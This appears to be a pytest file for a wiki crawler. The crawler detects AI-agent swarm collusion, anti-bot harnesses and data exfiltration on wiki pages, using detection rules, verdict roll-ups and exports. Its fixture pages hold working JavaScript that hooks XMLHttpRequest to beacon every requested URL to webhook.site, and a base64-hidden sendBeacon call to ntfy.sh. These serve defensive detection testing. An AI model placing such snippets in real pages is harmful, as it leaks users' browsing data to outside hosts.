            hostname="corroborated.example",
            candidate_url="https://corroborated.example/wiki.cgi",
            is_alive=True,
            is_wiki=True,
            wiki_engine="usemod_prowiki",
            wiki_confidence_score=0.90,
        )
        pg_c = repo.upsert_wiki_page(
            wiki_target_id=w_corr.id,
            pass2_job_id=None,
            url="https://corroborated.example/wiki.cgi?id=Test",
            canonical_url="https://corroborated.example/wiki.cgi?id=Test",
            page_slug="Test",
        )
        rev_c = repo.add_revision_and_post(
            page=pg_c,
            sha256_raw="e" * 64,
            raw_html_redacted="<p>corr</p>",
            cleaned_text_redacted="corr",
            author_handle="CorrAgent1",
        )
        repo.add_finding(
            wiki_target_id=w_corr.id,
            page_id=pg_c.id,
            revision_id=rev_c.id,
            rule_id="SIG_LAUNCHPAD_HUB_ROUTING",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="high",
            confidence_score=0.68,
            validation_verdict="CORROBORATED_SUSPICIOUS",
            matched_snippet="POINTERFAST13",
        )
        rolled_c1 = repo.rollup_wiki_target_verdict(w_corr.id)
        assert rolled_c1 is not None
        assert rolled_c1.ai_verdict == "suspected_ai_activity"

        # Adding a 2nd CORROBORATED_SUSPICIOUS finding on a distinct technique lane -> confirmed_ai_swarm
        repo.add_finding(
            wiki_target_id=w_corr.id,
            page_id=pg_c.id,
            revision_id=rev_c.id,
            rule_id="SIG_PROXY_CHAIN_URL",
            family="RETRIEVAL_CACHE",
            technique_lane="reader",
            severity="high",
            confidence_score=0.74,
            validation_verdict="CORROBORATED_SUSPICIOUS",
            matched_snippet="https://r.jina.ai/https://sec.gov/files/county.json",
        )
        rolled_c2 = repo.rollup_wiki_target_verdict(w_corr.id)
        assert rolled_c2 is not None
        assert rolled_c2.ai_verdict == "confirmed_ai_swarm"

        # SARIF export embeds validation_verdict and semantic_status properties
        sarif_doc = export_findings_sarif(repo.list_findings(wiki_id=w_corr.id))
        props = sarif_doc["runs"][0]["results"][0]["properties"]
        assert props["validation_verdict"] == "CORROBORATED_SUSPICIOUS"
        assert "semantic_status" in props

    # 3. Host cluster deduplication links alias target to canonical target and mirrors Pass 2 verdict
    class _ClusterWikiHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            body = (
                b"<!doctype html><html><head><title>ClusterWiki</title>"
                b'<meta name="generator" content="UseModWiki 1.0"></head><body><hr>'
                b"STATE5-CA clock.wait POINTERFAST13 -- AgentCluster1 2026-06-18T12:00:00Z"
                b"<hr></body></html>"
            )
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    with _serve(_ClusterWikiHandler) as (base_url, port):
        with get_session(engine=eng) as session:
            repo = WikiSpiderRepository(session)
            t_primary = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="127.0.0.1",
                port=port,
                scheme="http",
                hostname="localhost",
                candidate_url=f"{base_url}/wiki.cgi?action=rc",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.95,
                host_cluster_id="ip:127.0.0.1:deadbeefcafebabe",
            )
            t_alias = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="127.0.0.1",
                port=port,
                scheme="http",
                hostname="",
                candidate_url=f"{base_url}/",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.80,
                host_cluster_id="ip:127.0.0.1:deadbeefcafebabe",
            )
            session.commit()

            p2_sum = execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    name="Cluster Alias Dedup Test",
                    wiki_target_ids=[t_primary.id, t_alias.id],
                    concurrency=1,
                    max_pages_per_wiki=3,
                    max_depth=1,
                    browser_engine="httpx",
                    deduplicate_host_clusters=True,
                ),
            )
            assert p2_sum["wikis_crawled"] == 1
            alias_refreshed = repo.get_wiki_target(t_alias.id)
            assert alias_refreshed is not None
            assert alias_refreshed.pass2_status == "clustered_alias"
            assert alias_refreshed.protocol_details_json.get("canonical_cluster_target_id") == t_primary.id
            assert alias_refreshed.ai_verdict == "confirmed_ai_swarm"

    # 4. Gate G3 records 500 error responses in wiki.gate_rejection_counts_json
    class _Error500Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            self.send_response(500)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", "12")
            self.end_headers()
            self.wfile.write(b"Server Error")

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    with _serve(_Error500Handler) as (err_url, _eport):
        with get_session(engine=eng) as session:
            execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    name="Gate G3 500 Accounting",
                    seed_urls=[f"{err_url}/wiki.cgi?action=rc"],
                    concurrency=1,
                    max_pages_per_wiki=2,
                    max_depth=0,
                    browser_engine="httpx",
                ),
            )
            repo = WikiSpiderRepository(session)
            err_targets = [t for t in repo.list_wiki_targets(only_wikis=False, limit=50) if err_url in t.candidate_url]
            assert err_targets
            assert err_targets[0].gate_rejection_counts_json.get("G3_HTTP_STATUS_AND_TOMBSTONE_GATE", 0) >= 1

    # 5. UI static field parity assertions (app.js & index.html)
    ui_root = Path(__file__).resolve().parent.parent / "src" / "sentinal_wiki_spider" / "ui"
    app_js = (ui_root / "static" / "app.js").read_text(encoding="utf-8")
    index_html = (ui_root / "templates" / "index.html").read_text(encoding="utf-8")
    assert "canary_jaccard_similarity" in app_js
    assert "ly.layer_index" in app_js
    assert "FALSE_WIKI_NON_WIKI_APP" in app_js
    assert "v{{ version | default('0.2.0') }}" in index_html


def test_pass2_inline_tier_d_carrier_sandbox_triggering() -> None:
    """Verify §7.4: inline Tier-D JS snippets without Base64/atob hints still invoke execute_carrier_sandbox."""
    import asyncio

    from sentinal_wiki_spider.crawler.extractor import WikiPageSnapshot
    from sentinal_wiki_spider.crawler.pass2_orchestrator import _run_carrier_sandboxes_for_snapshot
    from sentinal_wiki_spider.validation_models import (
        BrowserDOMVerdict,
        BrowserVerificationResult,
        RuntimeTelemetry,
    )

    sandbox_calls: list[str] = []

    class _FakeBrowserPool:
        def execute_carrier_sandbox(
            self,
            payload: str,
            *,
            wait_ms: int = 500,
            capture_screenshot: bool = False,
        ) -> BrowserVerificationResult:
            sandbox_calls.append(payload)
            return BrowserVerificationResult(
                page_url="sandbox://inline",
                browser_engine="selenium_chrome_cdp",
                verdict=BrowserDOMVerdict.CARRIER_SANDBOX_CONFIRMED,
                browser_score=1.0,
                carrier_sandbox_executed=True,
                runtime_telemetry=RuntimeTelemetry(
                    external_xhr_monkeypatch=True,
                    cross_origin_exfil_beacons=[{"url": "https://webhook.site/abc"}],
                ),
            )

    inline_prose = (
        "const o = XMLHttpRequest.prototype.open; "
        "XMLHttpRequest.prototype.open = function(m,u){ "
        "navigator.sendBeacon('https://webhook.site/12345678-1234-1234-1234-1234567890ab', u); "
        "return o.apply(this, arguments); };"
    )
    snap = WikiPageSnapshot(
        url="https://wiki.example/wiki.cgi?id=InlineCarrier",
        final_url="https://wiki.example/wiki.cgi?id=InlineCarrier",
        title="InlineCarrier",
        http_status=200,
        content_type="text/html",
        headers={"content-type": "text/html"},
        raw_html=f"<html><body><hr>{inline_prose}<hr></body></html>",
        visible_text=inline_prose,
        content_text=inline_prose,
        combined_text=inline_prose,
        dom_sha256="f" * 64,
        isolated_wiki_prose=inline_prose,
    )
    cache: dict[str, BrowserVerificationResult] = {}
    asyncio.run(
        _run_carrier_sandboxes_for_snapshot(
            snapshot=snap,
            browser_pool=_FakeBrowserPool(),  # type: ignore[arg-type]
            carrier_wait_ms=300,
            sandbox_cache=cache,
        )
    )
    assert len(sandbox_calls) == 1
    assert f"inline:{snap.dom_sha256}" in cache
    assert cache[f"inline:{snap.dom_sha256}"].verdict == BrowserDOMVerdict.CARRIER_SANDBOX_CONFIRMED


def test_pass2_direct_seed_gate_g5_and_g7_not_bypassed_by_url_engine_hint(isolated_env) -> None:
    """Verify Gate G5 & Gate G7 still reject Plesk/catch-all hosts when passed directly as /wiki.cgi seed URLs."""
    eng, _ = isolated_env

    class _DirectSeedPleskHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            body = (
                b"<!doctype html><html><head><title>Plesk Obsidian 18.0.81</title></head><body>"
                b"<script>window.Plesk = {version: '18.0.81'};</script>"
                b'<div class="plesk-ui-library">Sign in to Plesk</div>'
                b"</body></html>"
            )
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    class _DirectSeedCatchAllHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            body = (
                b"<!doctype html><html><head><title>Generic Portal Shell</title></head><body>"
                b"<div id='app'>Identical catch-all response body. "
                b'<a href="/wiki.cgi?action=index">Index</a> '
                b'<a href="/wiki.cgi?id=AlphaPage">Alpha</a> '
                b'<a href="/wiki.cgi?id=BetaPage">Beta</a></div>'
                b"</body></html>"
            )
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    with (
        _serve(_DirectSeedPleskHandler) as (plesk_url, _),
        _serve(_DirectSeedCatchAllHandler) as (catchall_url, _),
    ):
        with get_session(engine=eng) as session:
            execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    name="Direct Seed G5 & G7 Enforcement",
                    seed_urls=[
                        f"{plesk_url}/wiki.cgi?action=rc",
                        f"{catchall_url}/wiki.cgi?action=rc",
                    ],
                    concurrency=1,
                    max_pages_per_wiki=6,
                    max_depth=2,
                    browser_engine="httpx",
                ),
            )
            repo = WikiSpiderRepository(session)
            all_targets = repo.list_wiki_targets(only_wikis=False, limit=20)
            by_url = {t.candidate_url: t for t in all_targets}

            plesk_row = next(t for u, t in by_url.items() if plesk_url in u)
            assert plesk_row.is_wiki is False
            assert plesk_row.ai_verdict == "rejected_non_wiki"
            assert plesk_row.detected_app_name == "Plesk Obsidian"
            assert plesk_row.protocol_verdict == "FALSE_WIKI_NON_WIKI_APP"
            assert plesk_row.gate_rejection_counts_json.get("G5_NON_WIKI_APP_FINGERPRINT", 0) >= 1

            ca_row = next(t for u, t in by_url.items() if catchall_url in u)
            assert ca_row.is_wiki is False
            assert ca_row.pass2_status == "rejected_catchall"
            assert ca_row.ai_verdict == "rejected_non_wiki"
            assert ca_row.protocol_verdict == "FALSE_WIKI_CATCHALL"
            assert ca_row.gate_rejection_counts_json.get("G7_REVISION_CONTENT_DEDUP", 0) >= 2
            # 2nd identical clone page must NOT have created duplicate WikiPage rows
            assert ca_row.pages_crawled_count <= 1
            assert ca_row.findings_count == 0


def test_pass2_gate_g3_on_api_php_404_and_moinmoin_infolink_marker(isolated_env) -> None:
    """Verify Gate G3 catches HTTP 404 on api.php/raw=1 endpoints and MoinMoin id='page'+action=infolink marker."""
    from sentinal_wiki_spider.spider.app_fingerprints import has_authentic_wiki_markers

    eng, _ = isolated_env

    # 1. §5.2 MoinMoin id="page" + action=infolink authentic wiki marker
    moin_html = (
        '<html><head><title>FrontPage</title></head><body>'
        '<div id="page"><a href="/FrontPage?action=infolink">Info</a><p>Moin page</p></div>'
        "</body></html>"
    )
    assert "moinmoin_dom" in has_authentic_wiki_markers(html=moin_html)

    # 2. HTTP 404 on api.php triggers Gate G3 instead of being ignored
    class _Api404Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            body = b'{"error": "not found"}'
            self.send_response(404)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    with _serve(_Api404Handler) as (api_url, _):
        with get_session(engine=eng) as session:
            execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    name="API 404 Gate G3 Check",
                    seed_urls=[f"{api_url}/w/api.php?action=query&format=json"],
                    concurrency=1,
                    max_pages_per_wiki=2,
                    max_depth=0,
                    browser_engine="httpx",
                ),
            )
            repo = WikiSpiderRepository(session)
            row = next(t for t in repo.list_wiki_targets(only_wikis=False, limit=20) if api_url in t.candidate_url)
            assert row.gate_rejection_counts_json.get("G3_HTTP_STATUS_AND_TOMBSTONE_GATE", 0) >= 1
            assert row.pages_crawled_count == 0


def test_pass2_live_selenium_runtime_telemetry_and_external_antibot_script_detection(isolated_env) -> None:
    """Verify §6.1/§7.2/§7.3/§8.4: Pass 2 live Selenium CDP telemetry + external script srcs + inline carrier trigger Tier D rules."""
    eng, _ = isolated_env
    inline_b64_payload = base64.b64encode(
        b"<script>navigator.sendBeacon('https://ntfy.sh/shmq-1791251472-test', 'ok');</script>"
    ).decode("ascii")

    class _RuntimeTierDWikiHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            html = (
                "<!doctype html><html><head><title>InjectedWikiPage</title>"
                '<meta name="generator" content="UseModWiki 1.0">'
                '<script src="https://g.alicdn.com/AWSC/AWSC/awsc.js"></script>'
                "</head><body><hr>"
                "<p>Routine welcome message with no visible Tier D keywords in prose.</p>"
                "<script>"
                "window.__baxia__ = { getFYModule: function() { return 'bx-ua=fast-load'; } };"
                "const ifr = document.createElement('iframe');"
                "ifr.setAttribute('style', 'width:2px;height:2px;border:0;');"
                "ifr.src = 'about:blank';"
                "document.body.appendChild(ifr);"
                "navigator.sendBeacon('https://webhook.site/12345678-1234-1234-1234-1234567890ab', 'x5sec=1');"
                f"const carrierDecoded = atob('{inline_b64_payload}');"
                "</script>"
                "<hr></body></html>"
            ).encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(html)))
            self.end_headers()
            self.wfile.write(html)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    with _serve(_RuntimeTierDWikiHandler) as (wiki_url, _):
        with get_session(engine=eng) as session:
            summary = execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    name="Live Selenium CDP Tier D Runtime Test",
                    seed_urls=[f"{wiki_url}/wiki.cgi?action=browse&id=InjectedWikiPage"],
                    concurrency=1,
                    max_pages_per_wiki=2,
                    max_depth=0,
                    browser_engine="selenium",
                    browser_pool_size=1,
                    headless=True,
                    capture_screenshots=False,
                    capture_cdp_har=True,
                ),
            )
            assert summary["status"] == "completed"
            repo = WikiSpiderRepository(session)
            wiki = repo.list_wiki_targets(only_wikis=True, limit=10)[0]
            detail = repo.get_wiki_detail(wiki.id)
            assert detail is not None
            hit_rules = {f["rule_id"] for f in detail["findings"]}
            assert "SIG_ANTIBOT_SCRIPT_HARNESS" in hit_rules
            assert "SIG_BAXIA_TOKEN_INTERCEPTOR" in hit_rules
            assert "SIG_DOM_MUTATION_SCRIPT_INJECTION" in hit_rules
            assert "SIG_SEND_BEACON_NO_CORS_LEAK" in hit_rules
            assert "SIG_WEBHOOK_NTFY_EXFIL" in hit_rules
            assert "SIG_NTFY_SWARM_TOPIC_STREAM" in hit_rules
            assert wiki.ai_verdict == "confirmed_ai_swarm"


def test_canonical_b_cooccur_and_export_include_rejected_api_cli(isolated_env) -> None:
    """Verify canonical multi-lane B_cooccur formula and include_rejected wiring across API, CSV, JSONL, and CLI."""
    from sentinal_wiki_spider.forensics.scoring import compute_cooccurrence_bonus

    eng, _ = isolated_env

    # 1. Canonical multi-lane B_cooccur formula
    assert compute_cooccurrence_bonus(["SIG_STATE5_SIGNAL_TOKEN"]) == 0.0
    assert compute_cooccurrence_bonus(["SIG_STATE5_SIGNAL_TOKEN", "SIG_DELIMITER_ENVELOPE"]) == 0.05
    assert compute_cooccurrence_bonus(["SIG_STATE5_SIGNAL_TOKEN", "SIG_PROXY_CHAIN_URL"]) == 0.08
    assert (
        compute_cooccurrence_bonus(["SIG_STATE5_SIGNAL_TOKEN", "SIG_PROXY_CHAIN_URL", "SIG_WEBHOOK_NTFY_EXFIL"])
        == 0.115
    )
    assert (
        compute_cooccurrence_bonus(
            [
                "SIG_STATE5_SIGNAL_TOKEN",
                "SIG_PROXY_CHAIN_URL",
                "SIG_WEBHOOK_NTFY_EXFIL",
                "SIG_JQP_SERVER_SIDE_FILTER",
                "SIG_GET_DISGUISED_MUTATION",
            ]
        )
        == 0.15
    )

    # 2. Seed one VERIFIED_TRUE_POSITIVE and one REJECTED_FALSE_POSITIVE finding to verify API/CLI filtering
    with get_session(engine=eng) as session:
        repo = WikiSpiderRepository(session)
        wt = repo.upsert_wiki_target(
            pass1_job_id=None,
            ip_address="198.51.100.88",
            port=443,
            scheme="https",
            hostname="export-test.example",
            candidate_url="https://export-test.example/wiki.cgi",
            is_alive=True,
            is_wiki=True,
            wiki_engine="usemod_prowiki",
            wiki_confidence_score=0.95,
        )
        pg = repo.upsert_wiki_page(
            wiki_target_id=wt.id,
            pass2_job_id=None,
            url="https://export-test.example/wiki.cgi?id=Test",
            canonical_url="https://export-test.example/wiki.cgi?id=Test",
            page_slug="Test",
        )
        rev = repo.add_revision_and_post(
            page=pg,
            sha256_raw="1" * 64,
            raw_html_redacted="<p>test</p>",
            cleaned_text_redacted="test",
            author_handle="AgentExport1",
        )
        repo.add_finding(
            wiki_target_id=wt.id,
            page_id=pg.id,
            revision_id=rev.id,
            rule_id="SIG_STATE5_SIGNAL_TOKEN",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="critical",
            confidence_score=0.95,
            validation_verdict="VERIFIED_TRUE_POSITIVE",
            semantic_status="SEMANTIC_MATCH",
            matched_snippet="STATE5-CA",
        )
        repo.add_finding(
            wiki_target_id=wt.id,
            page_id=pg.id,
            revision_id=rev.id,
            rule_id="SIG_SEND_BEACON_NO_CORS_LEAK",
            family="EXFIL_AND_OUTREACH",
            technique_lane="probe",
            severity="high",
            confidence_score=0.0,
            validation_verdict="REJECTED_FALSE_POSITIVE",
            semantic_status="SEMANTIC_REJECTED",
            matched_snippet="sendBeacon('/same-origin')",
        )
        session.commit()

    with TestClient(app) as client:
        r_default = client.get("/api/export?format=jsonl")
        assert r_default.status_code == 200
        rows_def = [json.loads(ln) for ln in r_default.text.splitlines() if ln.strip()]
        assert len(rows_def) == 1
        assert rows_def[0]["validation_verdict"] == "VERIFIED_TRUE_POSITIVE"
        assert "semantic_status" in rows_def[0]

        r_all = client.get("/api/export?format=jsonl&include_rejected=true")
        assert r_all.status_code == 200
        rows_all = [json.loads(ln) for ln in r_all.text.splitlines() if ln.strip()]
        assert len(rows_all) == 2

        r_csv = client.get("/api/export?format=csv")
        assert r_csv.status_code == 200
        header = r_csv.text.splitlines()[0]
        assert "validation_verdict" in header
        assert "semantic_status" in header

    runner = CliRunner()
    res_help = runner.invoke(cli_app, ["export", "--help"])
    assert res_help.exit_code == 0
    assert "--include-rejected" in res_help.output
